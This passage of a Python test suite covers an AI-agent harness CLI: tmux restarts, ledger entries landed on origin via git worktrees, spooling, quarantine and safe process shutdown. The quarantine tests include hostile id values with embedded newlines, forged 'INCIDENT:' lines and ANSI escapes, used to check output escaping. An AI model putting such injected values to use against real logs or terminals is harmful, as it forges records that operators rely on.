        )
        # T-5804: hermetic; no probe of the real tmux server (see TestTmuxKillWiring).
        with mock.patch("tools.harness._utc_now_ts", return_value="2026-08-18T12:00:00Z"), mock.patch(
            "tools.harness._tmux_session_live", return_value=False
        ), mock.patch(
            "tools.harness._request_handoff_first", side_effect=AssertionError("must not ask a live session")
        ), mock.patch(
            "tools.harness._kill_tmux_session", return_value=True
        ) as killed:
            buf1 = io.StringIO()
            with contextlib.redirect_stdout(buf1):
                code1 = harness.main(
                    ["orchestrator", "restart", "--reason", "first"], root=self.root, ledger_dir=self.ledger_dir
                )
            buf2 = io.StringIO()
            err2 = io.StringIO()
            with contextlib.redirect_stdout(buf2), contextlib.redirect_stderr(err2):
                code2 = harness.main(
                    ["orchestrator", "restart", "--reason", "second"], root=self.root, ledger_dir=self.ledger_dir
                )
        self.assertEqual(code1, 0)
        self.assertEqual(code2, 2)
        self.assertIn("already landed", err2.getvalue())
        # The refused second restart must NOT have fired a second tmux-kill —
        # this is the "worse" shape the reviewer flagged (emergency restart
        # already killed tmux before the crash, pre-fix).
        killed.assert_called_once()

    def test_different_verbs_same_second_do_not_collide(self):
        # Sanity check: the id includes action_slug, so hold + clear-hold on
        # the same persona in the same second are DIFFERENT ids and both
        # succeed — the fix must not over-refuse.
        with mock.patch("tools.harness._utc_now_ts", return_value="2026-08-18T12:00:00Z"):
            code1, _out1, _err1 = _run_capture_stderr(
                ["orchestrator", "hold", "claude/anthropic-code", "--reason", "x"],
                root=self.root, ledger_dir=self.ledger_dir,
            )
            code2, _out2, err2 = _run_capture_stderr(
                ["orchestrator", "clear-hold", "claude/anthropic-code", "--reason", "y"],
                root=self.root, ledger_dir=self.ledger_dir,
            )
        self.assertEqual(code1, 0)
        self.assertEqual(code2, 0)
        # T-4734: ORG-001 WARN lines (the harness writer conforms in T-4737)
        # are not a collision refusal; nothing else may reach stderr.
        self.assertEqual(_without_org001_warnings(err2), "")
        self.assertEqual(len(_read_ledger_entries(self.ledger_dir)), 2)

    def test_dry_run_never_triggers_collision_check(self):
        # Two dry-run calls in the same second must never refuse — nothing is
        # ever appended on a dry-run, so there is nothing to collide with.
        with mock.patch("tools.harness._utc_now_ts", return_value="2026-08-18T12:00:00Z"):
            code1, _out1, err1 = _run_capture_stderr(
                ["orchestrator", "hold", "claude/anthropic-code", "--dry-run", "--reason", "x"],
                root=self.root, ledger_dir=self.ledger_dir,
            )
            code2, _out2, err2 = _run_capture_stderr(
                ["orchestrator", "hold", "claude/anthropic-code", "--dry-run", "--reason", "y"],
                root=self.root, ledger_dir=self.ledger_dir,
            )
        self.assertEqual(code1, 0)
        self.assertEqual(code2, 0)
        self.assertEqual(err1, "")
        self.assertEqual(err2, "")
        self.assertEqual(_read_ledger_entries(self.ledger_dir), [])


class TestLedgerAppendFailureHandling(HarnessCliTestCase):
    """Reviewer item 3/4: unexpected append_entry failures must print a
    clean `harness: error: ...` message, never a raw traceback."""

    def test_unexpected_append_entry_failure_is_clean_not_a_traceback(self):
        with mock.patch("tools.harness.append_entry", side_effect=OSError("disk full")):
            code, _out, err = _run_capture_stderr(
                ["orchestrator", "hold", "claude/anthropic-code", "--reason", "x"],
                root=self.root, ledger_dir=self.ledger_dir,
            )
        self.assertEqual(code, 2)
        self.assertIn("harness: error:", err)
        self.assertIn("failed to append ledger entry", err)

    def test_unexpected_collision_precheck_failure_is_clean_not_a_traceback(self):
        with mock.patch("tools.harness.existing_entry_ids", side_effect=OSError("permission denied")):
            code, _out, err = _run_capture_stderr(
                ["orchestrator", "hold", "claude/anthropic-code", "--reason", "x"],
                root=self.root, ledger_dir=self.ledger_dir,
            )
        self.assertEqual(code, 2)
        self.assertIn("harness: error:", err)
        # And critically: the handler must not have run either, since the
        # precheck failure happens before dispatch.
        self.assertEqual(hs.load_holds("orchestrator", root=self.root)["holds"], {})


def _git(*args, cwd):
    import subprocess

    return subprocess.run(["git", *args], cwd=cwd, capture_output=True, text=True, check=True).stdout


class _LandingFixture(unittest.TestCase):
    """T-5021: with no ledger_dir (production), an override's ledger entry lands on
    origin/main from a throwaway worktree and NEVER dirties the clone harness.py
    runs from (the seat's). Real git against a tmp bare origin + tmp seat clone."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        base = Path(self._tmp.name)
        gitconfig = base / "gitconfig"
        gitconfig.write_text("", encoding="utf-8")
        env = mock.patch.dict(
            "os.environ",
            {
                "GIT_CONFIG_GLOBAL": str(gitconfig),
                "GIT_CONFIG_NOSYSTEM": "1",
                "GIT_AUTHOR_NAME": "seat",
                "GIT_AUTHOR_EMAIL": "seat@example.invalid",
                "GIT_COMMITTER_NAME": "seat",
                "GIT_COMMITTER_EMAIL": "seat@example.invalid",
            },
        )
        env.start()
        self.addCleanup(env.stop)
        self.origin = base / "origin.git"
        self.seat = base / "seat-clone"
        self.state = base / "state"
        self.land_tmp = base / "landing-tmp"
        self.land_tmp.mkdir()
        _git("init", "-q", "--bare", "-b", "main", str(self.origin), cwd=base)
        _git("clone", "-q", str(self.origin), str(self.seat), cwd=base)
        (self.seat / "ledger").mkdir()
        (self.seat / "ledger" / ".keep").write_text("", encoding="utf-8")
        _git("add", "ledger/.keep", cwd=self.seat)
        _git("commit", "-q", "-m", "seed", cwd=self.seat)
        _git("push", "-q", "origin", "HEAD:main", cwd=self.seat)

    def tearDown(self):
        self._tmp.cleanup()

    def _main(self, argv):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err), mock.patch(
            "tools.harness._kill_tmux_session", return_value=False
        ):
            code = harness.main(
                argv, root=self.state, repo_root=self.seat, landing_tmp_root=self.land_tmp
            )
        return code, out.getvalue(), err.getvalue()

    def _origin_entries(self) -> list[dict]:
        listing = _git("ls-tree", "-r", "--name-only", "main", cwd=self.origin).split()
        entries = []
        for name in listing:
            if name.endswith(".jsonl"):
                text = _git("show", f"main:{name}", cwd=self.origin)
                entries += [json.loads(line) for line in text.splitlines() if line.strip()]
        return entries

    def _assert_seat_clone_untouched(self):
        self.assertEqual(_git("status", "--porcelain", "--untracked-files=all", cwd=self.seat), "")
        self.assertEqual([p.name for p in (self.seat / "ledger").iterdir()], [".keep"])
        worktrees = [line for line in _git("worktree", "list", "--porcelain", cwd=self.seat).splitlines()
                     if line.startswith("worktree ")]
        self.assertEqual(len(worktrees), 1)
        self.assertEqual(list(self.land_tmp.iterdir()), [])

class TestOverrideLandsOnOriginNotSeatClone(_LandingFixture):
    def setUp(self):
        super().setUp()
        _freeze_skew_check(self)

    def test_hold_lands_on_origin_and_leaves_the_seat_clone_clean(self):
        code, out, err = self._main(
            ["--operator", "orchestrator", "specialist", "hold", "claude/interactive-subscription", "--reason", "T-5021"]
        )
        self.assertEqual(code, 0, err)
        self.assertIn("hold on specialist", out)
        entries = self._origin_entries()
        self.assertEqual([e["action"] for e in entries], ["harness_override"])
        self.assertEqual(entries[0]["agent"], harness.ledger_identity_for_operator("orchestrator")[0])
        self._assert_seat_clone_untouched()
        self.assertFalse(harness.spool_path(self.state).exists())
        self.assertIn("claude/interactive-subscription", hs.load_holds("specialist", root=self.state)["holds"])

    def test_unreachable_origin_spools_0600_then_next_run_drains_idempotently(self):
        good_url = _git("remote", "get-url", "origin", cwd=self.seat).strip()
        _git("remote", "set-url", "origin", str(self.seat.parent / "missing.git"), cwd=self.seat)
        code, out, err = self._main(["specialist", "hold", "claude/interactive-subscription", "--reason", "down"])
        self.assertEqual(code, 2)
        self.assertIn("hold on specialist", out)
        self.assertIn("did not reach origin/main", err)
        spool = harness.spool_path(self.state)
        self.assertEqual(spool.stat().st_mode & 0o777, 0o600)
        self.assertEqual(len(harness._read_spool(self.state)), 1)
        self._assert_seat_clone_untouched()
        # The override itself took effect.
        self.assertIn("claude/interactive-subscription", hs.load_holds("specialist", root=self.state)["holds"])

        _git("remote", "set-url", "origin", good_url, cwd=self.seat)
        with mock.patch("tools.harness._utc_now_ts", return_value="2026-10-15T03:00:00Z"):
            code, _out, err = self._main(["specialist", "clear-hold", "claude/interactive-subscription", "--reason", "up"])
        self.assertEqual(code, 0, err)
        self.assertEqual(
            sorted(e["id"].split("-override-", 1)[1] for e in self._origin_entries()), ["clear-hold", "hold"]
        )
        self.assertFalse(spool.exists())
        self._assert_seat_clone_untouched()

    def test_spooled_entry_already_on_origin_is_dropped_not_duplicated(self):
        code, _out, err = self._main(["specialist", "hold", "codex/interactive-chatgpt", "--reason", "a"])
        self.assertEqual(code, 0, err)
        landed = self._origin_entries()[0]
        harness._append_spool(self.state, landed)  # a crash after the landing, before the drain
        with mock.patch("tools.harness._utc_now_ts", return_value="2026-10-15T03:00:00Z"):
            code, _out, err = self._main(["specialist", "clear-hold", "codex/interactive-chatgpt", "--reason", "b"])
        self.assertEqual(code, 0, err)
        ids = [e["id"] for e in self._origin_entries()]
        self.assertEqual(len(ids), len(set(ids)))
        self.assertEqual(len(ids), 2)
        self.assertFalse(harness.spool_path(self.state).exists())

    def test_network_steps_are_bounded_by_a_timeout(self):
        import subprocess

        real_run = subprocess.run
        seen: list[tuple] = []

        def run(cmd, *args, **kwargs):
            if cmd[:2] == ["git", "fetch"]:
                seen.append(tuple(cmd))
                raise subprocess.TimeoutExpired(cmd, kwargs["timeout"])
            return real_run(cmd, *args, **kwargs)

        with mock.patch("tools.harness.subprocess.run", side_effect=run):
            code, _out, err = self._main(["specialist", "hold", "codex/interactive-chatgpt", "--reason", "slow"])
        self.assertEqual(code, 2)
        self.assertIn(f"timed out after {harness.GIT_FETCH_TIMEOUT_SECONDS}s", err)
        self.assertTrue(seen)
        self.assertEqual(len(harness._read_spool(self.state)), 1)
        self._assert_seat_clone_untouched()

    def test_dry_run_writes_nothing_anywhere(self):
        code, _out, _err = self._main(["--dry-run", "specialist", "hold", "codex/interactive-chatgpt", "--reason", "d"])
        self.assertEqual(code, 0)
        self.assertEqual(self._origin_entries(), [])
        self.assertFalse(harness.spool_path(self.state).exists())
        self._assert_seat_clone_untouched()

    def test_status_reports_unlanded_entries_on_a_separate_line_only_when_present(self):
        probe = lambda bindings: None  # noqa: E731
        args = harness.build_parser().parse_args(["specialist", "status"])
        before = io.StringIO()
        with contextlib.redirect_stdout(before):
            harness._do_status(args, root=self.state, pane_probe=probe)
        self.assertNotIn("unlanded", before.getvalue())
        harness._append_spool(self.state, {"id": "x", "summary": "s"})
        after = io.StringIO()
        with contextlib.redirect_stdout(after):
            harness._do_status(args, root=self.state, pane_probe=probe)
        self.assertEqual(after.getvalue().splitlines()[:-1], before.getvalue().splitlines())
        self.assertEqual(
            after.getvalue().splitlines()[-1],
            f"unlanded ledger entries: 1 (spooled at {harness.spool_path(self.state)})",
        )

    def test_a_permanently_bad_spooled_entry_is_quarantined_and_does_not_block(self):
        bad = {"id": "bad-entry", "ts": "not-a-timestamp", "agent": "x", "action": "harness_override"}
        harness._append_spool(self.state, bad)
        code, _out, err = self._main(["specialist", "hold", "codex/interactive-chatgpt", "--reason", "q"])
        self.assertEqual(code, 0, err)
        self.assertEqual([e["action"] for e in self._origin_entries()], ["harness_override"])
        self.assertNotIn("bad-entry", [e["id"] for e in self._origin_entries()])
        self.assertFalse(harness.spool_path(self.state).exists())
        rows = harness._read_quarantine(self.state)
        self.assertEqual([r["entry"]["id"] for r in rows], ["bad-entry"])
        self.assertIn("ledger writer refused", rows[0]["reason"])
        self.assertEqual(harness.quarantine_path(self.state).stat().st_mode & 0o777, 0o600)
        # A later override is not blocked by it either.
        with mock.patch("tools.harness._utc_now_ts", return_value="2026-10-15T03:00:00Z"):
            code, _out, err = self._main(["specialist", "clear-hold", "codex/interactive-chatgpt", "--reason", "q2"])
        self.assertEqual(code, 0, err)
        self.assertEqual(len(harness._read_quarantine(self.state)), 1)
        self._assert_seat_clone_untouched()

    def test_a_conflicting_spooled_entry_is_quarantined_and_the_new_one_lands(self):
        code, _out, err = self._main(["specialist", "hold", "codex/interactive-chatgpt", "--reason", "a"])
        self.assertEqual(code, 0, err)
        on_main = self._origin_entries()[0]
        harness._append_spool(self.state, {**on_main, "summary": "a different body"})
        with mock.patch("tools.harness._utc_now_ts", return_value="2026-10-15T03:00:00Z"):
            code, _out, err = self._main(["specialist", "clear-hold", "codex/interactive-chatgpt", "--reason", "b"])
        self.assertEqual(code, 0, err)
        self.assertEqual(len(self._origin_entries()), 2)
        rows = harness._read_quarantine(self.state)
        self.assertEqual([r["entry"]["id"] for r in rows], [on_main["id"]])
        self.assertIn("different content", rows[0]["reason"])
        self.assertFalse(harness.spool_path(self.state).exists())

    def test_status_reports_quarantined_entries_on_a_separate_line(self):
        probe = lambda bindings: None  # noqa: E731
        args = harness.build_parser().parse_args(["specialist", "status"])
        harness._append_quarantine(self.state, {"id": "x"}, "why")
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            harness._do_status(args, root=self.state, pane_probe=probe)
        self.assertEqual(
            out.getvalue().splitlines()[-1],
            f"quarantined ledger entries: 1 (at {harness.quarantine_path(self.state)})",
        )

    def test_quarantine_list_never_prints_forged_lines_from_a_hostile_row(self):
        """T-6707: a seat writes its own quarantine.jsonl; a newline in the id or a persona ref must not forge lines."""
        evil_id = "e2\n  INCIDENT: forged-id\x1b[8m"
        evil_ref = "specialist\nINCIDENT: forged-ref\x1b[8m"
        harness._append_quarantine(
            self.state, {"id": evil_id, "links": [{"type": "persona", "ref": evil_ref}]},
            "why\nINCIDENT: forged-reason")
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = harness.main(["--operator", "operator", "specialist", "quarantine", "list"],
                                root=self.state, ledger_dir=self.state / "ledger")
        self.assertEqual(code, 0)
        lines = out.getvalue().splitlines()
        self.assertEqual(len(lines), 2, lines)  # header + exactly one row line
        self.assertFalse(any(l.lstrip().startswith("INCIDENT") for l in lines), lines)
        self.assertNotIn("\x1b", out.getvalue())
        self.assertIn("e2\\n  INCIDENT: forged-id", lines[1])
        # land/drop never echo the raw id either (the dry-run summary carries it)
        row = harness._quarantine_row(self.state, evil_id)
        self.assertEqual(row["entry"]["id"], evil_id)
        err = io.StringIO()
        with contextlib.redirect_stdout(io.StringIO()) as o2, contextlib.redirect_stderr(err):
            harness.main(["--operator", "operator", "specialist", "quarantine", "drop", evil_id, "--reason", "x", "--dry-run"],
                         root=self.state, ledger_dir=self.state / "ledger")
        self.assertNotIn("\x1b", o2.getvalue() + err.getvalue())
        self.assertFalse(any(l.lstrip().startswith("INCIDENT") for l in (o2.getvalue() + err.getvalue()).splitlines()))

    def test_quarantine_real_land_and_drop_by_index_escape_hostile_ids(self):
        """T-6713: the copy-safe selector reaches real land/drop, whose summaries stay one line."""
        drop_id = "drop\n  INCIDENT: forged-drop\x1b[8m"
        land_id = "land\n  INCIDENT: forged-land\x1b[8m"
        harness._append_quarantine(self.state, {"id": drop_id}, "drop reason")
        harness._append_quarantine(self.state, {"id": land_id}, "land reason")

        code, listed, err = self._main(["--operator", "operator", "specialist", "quarantine", "list"])
        self.assertEqual(code, 0, err)
        self.assertEqual(len(listed.splitlines()), 3, listed)
        self.assertIn("[1] drop\\n  INCIDENT: forged-drop", listed.splitlines()[1])
        self.assertIn("[2] land\\n  INCIDENT: forged-land", listed.splitlines()[2])

        code, dropped, err = self._main([
            "--operator", "operator", "specialist", "quarantine", "drop", "--index", "1", "--reason", "discard",
        ])
        self.assertEqual(code, 0, err)
        self.assertEqual(len(dropped.splitlines()), 1, dropped)
        self.assertIn("drop\\n  INCIDENT: forged-drop", dropped)
        self.assertNotIn("\x1b", dropped)

        # The remaining row is now index 1; land it through the same copy-safe selector.
        code, landed, err = self._main([
            "--operator", "operator", "specialist", "quarantine", "land", "--index", "1", "--reason", "accept",
        ])
        self.assertEqual(code, 0, err)
        self.assertEqual(len(landed.splitlines()), 1, landed)
        self.assertIn("land\\n  INCIDENT: forged-land", landed)
        self.assertNotIn("\x1b", landed)
        summaries = [entry["summary"] for entry in self._origin_entries()]
        self.assertEqual(len(summaries), 2)
        self.assertTrue(all(len(summary.splitlines()) == 1 for summary in summaries), summaries)
        self.assertFalse(harness._open_quarantine(self.state))

    def test_crash_leftovers_are_swept_and_pruned(self):
        import os
        import shutil
        import time

        crashed = self.land_tmp / "harness-ledger-crashed"
        _git("worktree", "add", "-q", "--detach", str(crashed / "wt"), "HEAD", cwd=self.seat)
        old = time.time() - harness.STALE_LANDING_DIR_SECONDS - 60
        os.utime(crashed, (old, old))
        fresh = self.land_tmp / "harness-ledger-in-flight"
        fresh.mkdir()
        unrelated = self.land_tmp / "someone-else-old"
        unrelated.mkdir()
        os.utime(unrelated, (old, old))
        # The crashed run's checkout dir is gone but its .git/worktrees record stays.
        shutil.rmtree(crashed / "wt")
        os.utime(crashed, (old, old))
        code, _out, err = self._main(["specialist", "hold", "codex/interactive-chatgpt", "--reason", "s"])
        self.assertEqual(code, 0, err)
        self.assertEqual(sorted(p.name for p in self.land_tmp.iterdir()), ["harness-ledger-in-flight", "someone-else-old"])
        worktrees = [line for line in _git("worktree", "list", "--porcelain", cwd=self.seat).splitlines()
                     if line.startswith("worktree ")]
        self.assertEqual(len(worktrees), 1)

    def test_the_spool_lock_is_not_held_across_the_network(self):
        import fcntl
        import os

        observed = []

        def land(entries, **kwargs):
            lock = harness.spool_path(self.state).with_suffix(".lock")
            fd = os.open(lock, os.O_RDWR)
            try:
                fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)  # raises if the caller holds it
                observed.append("free")
                fcntl.flock(fd, fcntl.LOCK_UN)
            finally:
                os.close(fd)
            return harness.LandingResult(True, "stub", landed=tuple(e["id"] for e in entries))

        with mock.patch("tools.harness.land_ledger_entries", side_effect=land):
            code, _out, err = self._main(["specialist", "hold", "codex/interactive-chatgpt", "--reason", "l"])
        self.assertEqual(code, 0, err)
        self.assertEqual(observed, ["free"])

    def test_ledger_dir_callers_keep_the_direct_append_and_exit_codes(self):
        ledger_dir = Path(self._tmp.name) / "ledger-direct"
        ledger_dir.mkdir()
        with mock.patch("tools.harness.land_ledger_entries") as lander:
            code, _out = _run(["specialist", "hold", "codex/interactive-chatgpt", "--reason", "t"],
                              root=self.state, ledger_dir=ledger_dir)
            with mock.patch("tools.harness.append_entry", side_effect=RuntimeError("disk full")):
                code2, _o, err2 = _run_capture_stderr(
                    ["specialist", "clear-hold", "codex/interactive-chatgpt", "--reason", "t"],
                    root=self.state, ledger_dir=ledger_dir,
                )
        self.assertEqual(code, 0)
        self.assertEqual(len(_read_ledger_entries(ledger_dir)), 1)
        lander.assert_not_called()
        self.assertEqual(code2, 2)
        self.assertIn("failed to append ledger entry", err2)
        self.assertFalse(harness.spool_path(self.state).exists())


class TestOperatorRestartMarker(HarnessCliTestCase):
    """T-5483: restart drops a durable marker BEFORE the kill; fail-open; dry-run writes none."""

    def _seed_active(self):
        path = hs.active_runtime_path("orchestrator", root=self.root)
        path.parent.mkdir(parents=True)
        path.write_text(
            json.dumps({"schema": hs.SCHEMA_ACTIVE_RUNTIME, "runtime": "claude/anthropic-code",
                        "tmux_session": "s1", "pid": 4242}),
            encoding="utf-8",
        )

    def _restart(self, extra=(), *, live=True, kill=None, write_patch=None):
        seen = {}

        def fake_kill(session, dry_run):
            seen["marker_at_kill"] = hs.load_operator_restart_marker("orchestrator", root=self.root)
            return True

        out, err = io.StringIO(), io.StringIO()
        with (
            contextlib.redirect_stdout(out), contextlib.redirect_stderr(err),
            mock.patch("tools.harness._tmux_session_live", return_value=live),
            mock.patch("tools.harness._request_handoff_first",
                       return_value=__import__("tools.handoff_first", fromlist=["x"]).HandoffOutcome(True, "ok", Path("/x"))),
            mock.patch("tools.harness._kill_tmux_session", side_effect=kill or fake_kill),
        ):
            if write_patch is not None:
                with mock.patch.object(hs, "write_operator_restart_marker", side_effect=write_patch):
                    code = harness.main(["orchestrator", "restart", "--reason", "x", *extra],
                                        root=self.root, ledger_dir=self.ledger_dir)
            else:
                code = harness.main(["orchestrator", "restart", "--reason", "x", *extra],
                                    root=self.root, ledger_dir=self.ledger_dir)
        return code, seen, err.getvalue()

    def test_marker_written_before_kill_with_fields(self):
        self._seed_active()
        code, seen, _err = self._restart()
        self.assertEqual(code, 0)
        marker = seen["marker_at_kill"]
        self.assertEqual(marker["runtime"], "claude/anthropic-code")
        self.assertEqual(marker["pid"], 4242)
        self.assertEqual(marker["tmux_session"], "s1")
        self.assertTrue(marker["correlation_id"])
        self.assertTrue(marker["ts"])

    def test_dry_run_writes_no_marker(self):
        self._seed_active()
        code, seen, _err = self._restart(["--dry-run"])
        self.assertEqual(code, 0)
        self.assertIsNone(seen["marker_at_kill"])
        self.assertFalse(hs.operator_restart_path("orchestrator", root=self.root).exists())

    def test_no_active_runtime_cache_no_marker(self):
        code, _seen, _err = self._restart()
        self.assertEqual(code, 0)
        self.assertFalse(hs.operator_restart_path("orchestrator", root=self.root).exists())

    def test_marker_removed_when_session_was_not_live(self):
        self._seed_active()
        _code, _seen, _err = self._restart(kill=lambda session, dry_run: False)
        self.assertFalse(hs.operator_restart_path("orchestrator", root=self.root).exists())

    def test_marker_write_failure_is_fail_open(self):
        self._seed_active()
        code, seen, err = self._restart(write_patch=OSError("disk full"))
        self.assertEqual(code, 0)  # the restart still happened
        self.assertIsNone(seen["marker_at_kill"])
        self.assertIn("marker not written", err)


class TestControllerOwnedRestartCleanup(HarnessCliTestCase):
    """T-6180: controller-owned app-server panes must unwind before tmux dies."""

    @staticmethod
    def _completed(returncode=0, stdout=""):
        return mock.Mock(returncode=returncode, stdout=stdout)

    def test_controller_owned_wrapper_gets_pidfd_term_and_cleanup_completes(self):
        pane = "4321\t/usr/bin/python3 /repo/harness/codex/appserver_supervise.py --controller-owned\n"
        calls = [self._completed(), self._completed(stdout=pane), self._completed(stdout=pane)]
        with mock.patch.object(harness.subprocess, "run", side_effect=calls) as run, \
                mock.patch.object(harness.os, "pidfd_open", return_value=71) as pidfd_open, \
                mock.patch.object(harness.os, "close") as close, \
                mock.patch.object(harness.signal, "pidfd_send_signal") as send, \
                mock.patch.object(
                    harness, "_live_process_identity",
                    return_value=(123, ("python3", "/repo/appserver_supervise.py", "--controller-owned")),
                ), \
                mock.patch.object(harness.select, "select", return_value=([71], [], [])):
            self.assertTrue(harness._kill_tmux_session("s1", dry_run=False))

        pidfd_open.assert_called_once_with(4321)
        send.assert_called_once_with(71, signal.SIGTERM)
        close.assert_called_once_with(71)
        self.assertNotIn(["tmux", "kill-session", "-t", "=s1"], [c.args[0] for c in run.call_args_list])

    def test_controller_owned_wrapper_identity_change_refuses_before_signal(self):
        pane1 = "4321\t/usr/bin/python3 /repo/harness/codex/appserver_supervise.py --controller-owned\n"
        pane2 = "9876\t/usr/bin/python3 /repo/harness/codex/appserver_supervise.py --controller-owned\n"
        calls = [self._completed(), self._completed(stdout=pane1), self._completed(stdout=pane2)]
        with mock.patch.object(harness.subprocess, "run", side_effect=calls), \
                mock.patch.object(harness.os, "pidfd_open", return_value=71), \
                mock.patch.object(harness.os, "close"), \
                mock.patch.object(
                    harness, "_live_process_identity",
                    return_value=(123, ("python3", "/repo/appserver_supervise.py", "--controller-owned")),
                ), \
                mock.patch.object(harness.signal, "pidfd_send_signal") as send:
            with self.assertRaisesRegex(hs.HarnessStateError, "pane identity changed"):
                harness._kill_tmux_session("s1", dry_run=False)
        send.assert_not_called()

    def test_controller_owned_wrapper_cleanup_timeout_never_hard_kills_tmux(self):
        pane = "4321\t/usr/bin/python3 /repo/harness/codex/appserver_supervise.py --controller-owned\n"
        calls = [self._completed(), self._completed(stdout=pane), self._completed(stdout=pane)]
        with mock.patch.object(harness.subprocess, "run", side_effect=calls) as run, \
                mock.patch.object(harness.os, "pidfd_open", return_value=71), \
                mock.patch.object(harness.os, "close"), \
                mock.patch.object(
                    harness, "_live_process_identity",
                    return_value=(123, ("python3", "/repo/appserver_supervise.py", "--controller-owned")),
                ), \
                mock.patch.object(harness.signal, "pidfd_send_signal"), \
                mock.patch.object(harness.select, "select", return_value=([], [], [])), \
                mock.patch.object(harness.time, "monotonic", side_effect=[0.0, 0.0, 46.0]):
            with self.assertRaisesRegex(hs.HarnessStateError, "cleanup did not complete"):
                harness._kill_tmux_session("s1", dry_run=False)
        self.assertNotIn(["tmux", "kill-session", "-t", "=s1"], [c.args[0] for c in run.call_args_list])

    def test_tmux_probe_failure_cannot_replace_pidfd_extinction_receipt(self):
        pane = "4321\t/usr/bin/python3 /repo/harness/codex/appserver_supervise.py --controller-owned\n"
        calls = [self._completed(), self._completed(stdout=pane), self._completed(stdout=pane)]
        with mock.patch.object(harness.subprocess, "run", side_effect=calls) as run, \
                mock.patch.object(harness.os, "pidfd_open", return_value=71), \
                mock.patch.object(harness.os, "close"), \
                mock.patch.object(
                    harness, "_live_process_identity",
                    return_value=(123, ("python3", "/repo/appserver_supervise.py", "--controller-owned")),
                ), \
                mock.patch.object(harness.signal, "pidfd_send_signal"), \
                mock.patch.object(harness, "_tmux_session_live", return_value=False), \
                mock.patch.object(harness.select, "select", return_value=([], [], [])), \
                mock.patch.object(harness.time, "monotonic", side_effect=[0.0, 0.0, 46.0]):
            with self.assertRaisesRegex(hs.HarnessStateError, "pinned wrapper remained live"):
                harness._kill_tmux_session("s1", dry_run=False)
        self.assertNotIn(["tmux", "kill-session", "-t", "=s1"], [c.args[0] for c in run.call_args_list])

    def test_real_pidfd_refuses_when_tmux_probe_fails_but_wrapper_stays_alive(self):
        fixture = Path(self._tmp.name)
        ready = fixture / "sigterm-ignored.ready"
        wrapper = subprocess.Popen([
            sys.executable,
            "-c",
            (
                "import signal,time,pathlib; "
                "signal.signal(signal.SIGTERM, signal.SIG_IGN); "
                f"pathlib.Path({str(ready)!r}).touch(); "
                "time.sleep(60)"
            ),
        ])
        def cleanup_wrapper():
            if wrapper.poll() is None:
                wrapper.kill()
            wrapper.wait(timeout=5)

        self.addCleanup(cleanup_wrapper)
        deadline = time.monotonic() + 5
        while not ready.exists() and time.monotonic() < deadline:
            time.sleep(0.01)
        self.assertTrue(ready.exists())
        pane_command = "/repo/harness/codex/appserver_supervise.py --controller-owned"

        with mock.patch.object(
            harness, "_tmux_pane_identity", return_value=(wrapper.pid, pane_command)
        ), mock.patch.object(
            harness, "_live_process_identity",
            return_value=(123, (sys.executable, "/repo/appserver_supervise.py", "--controller-owned")),
        ), mock.patch.object(harness, "_tmux_session_live", return_value=False):
            with self.assertRaisesRegex(hs.HarnessStateError, "pinned wrapper remained live"):
                harness._graceful_controller_owned_shutdown(
                    "s1", wrapper.pid, pane_command, timeout=0.05
                )

        self.assertIsNone(wrapper.poll(), "tmux probe failure must not fake wrapper extinction")

    def test_tmux_wrapper_history_cannot_classify_live_sleep_process(self):
        sleeper = subprocess.Popen(["sleep", "60"])
        def cleanup_sleeper():
            if sleeper.poll() is None:
                sleeper.kill()
            sleeper.wait(timeout=5)

        self.addCleanup(cleanup_sleeper)
        # Popen returns after fork, not after the child has completed exec.
        # Wait for the exact fixture argv so an empty pre-exec cmdline cannot
        # make this test pass through the wrong fail-closed refusal.
        deadline = time.monotonic() + 5
        observed_argv = ()
        while time.monotonic() < deadline:
            try:
                raw = Path(f"/proc/{sleeper.pid}/cmdline").read_bytes()
            except FileNotFoundError:
                break
            observed_argv = tuple(part for part in raw.split(b"\0") if part)
            if observed_argv and Path(os.fsdecode(observed_argv[0])).name == "sleep":
                break
            time.sleep(0.01)
        self.assertTrue(observed_argv, "sleep fixture never exposed readable argv")
        self.assertEqual(Path(os.fsdecode(observed_argv[0])).name, "sleep")
        pane_command = "/repo/harness/codex/appserver_supervise.py --controller-owned"
        with mock.patch.object(
            harness, "_tmux_pane_identity", return_value=(sleeper.pid, pane_command)
        ), mock.patch.object(harness.signal, "pidfd_send_signal") as send:
            with self.assertRaisesRegex(hs.HarnessStateError, "live pane argv does not match"):
                harness._graceful_controller_owned_shutdown(
                    "s1", sleeper.pid, pane_command, timeout=0.05
                )
        send.assert_not_called()
        self.assertIsNone(sleeper.poll(), "unrelated live process must not be signalled")

    def test_plain_codex_pane_keeps_existing_tmux_kill_path(self):
        pane = "4321\tnode /usr/bin/codex resume thread-1\n"
        calls = [self._completed(), self._completed(stdout=pane), self._completed()]
        with mock.patch.object(harness.subprocess, "run", side_effect=calls) as run:
            self.assertTrue(harness._kill_tmux_session("s1", dry_run=False))
        self.assertIn(["tmux", "kill-session", "-t", "=s1"], [c.args[0] for c in run.call_args_list])

    @unittest.skipUnless(shutil.which("tmux"), "needs tmux")
    def test_real_tmux_restart_waits_for_wrapper_to_reap_all_children(self):
        fixture = Path(self._tmp.name)
        real_tmux = shutil.which("tmux")
        socket_name = f"t6180-{os.getpid()}"
        shim = fixture / "tmux"
        shim.write_text(f"#!/bin/sh\nexec {real_tmux} -L {socket_name} \"$@\"\n")
        shim.chmod(0o755)
        wrapper = fixture / "appserver_supervise.py"
        children = fixture / "children.json"
        wrapper.write_text(textwrap.dedent(f"""\
            #!{sys.executable}
            import json, signal, subprocess, sys, time
            children = [subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(60)'], start_new_session=True) for _ in range(3)]
            with open({str(children)!r}, 'w') as fh:
                json.dump([p.pid for p in children], fh)
            def stop(*_args):
                for p in children:
                    p.terminate()
                for p in children:
                    p.wait(timeout=5)
                raise SystemExit(0)
            signal.signal(signal.SIGTERM, stop)
            while True:
                time.sleep(1)
        """))
        wrapper.chmod(0o755)
        env = {**os.environ, "PATH": f"{fixture}:{os.environ['PATH']}", "TMUX": ""}
        session = "t6180-controller-owned"
        with mock.patch.dict(os.environ, env, clear=True):
            subprocess.run(
                ["tmux", "new-session", "-d", "-s", session,
                 str(wrapper), "--controller-owned"], check=True,
            )
            self.addCleanup(
                lambda: subprocess.run(
                    [real_tmux, "-L", socket_name, "kill-server"], capture_output=True
                )
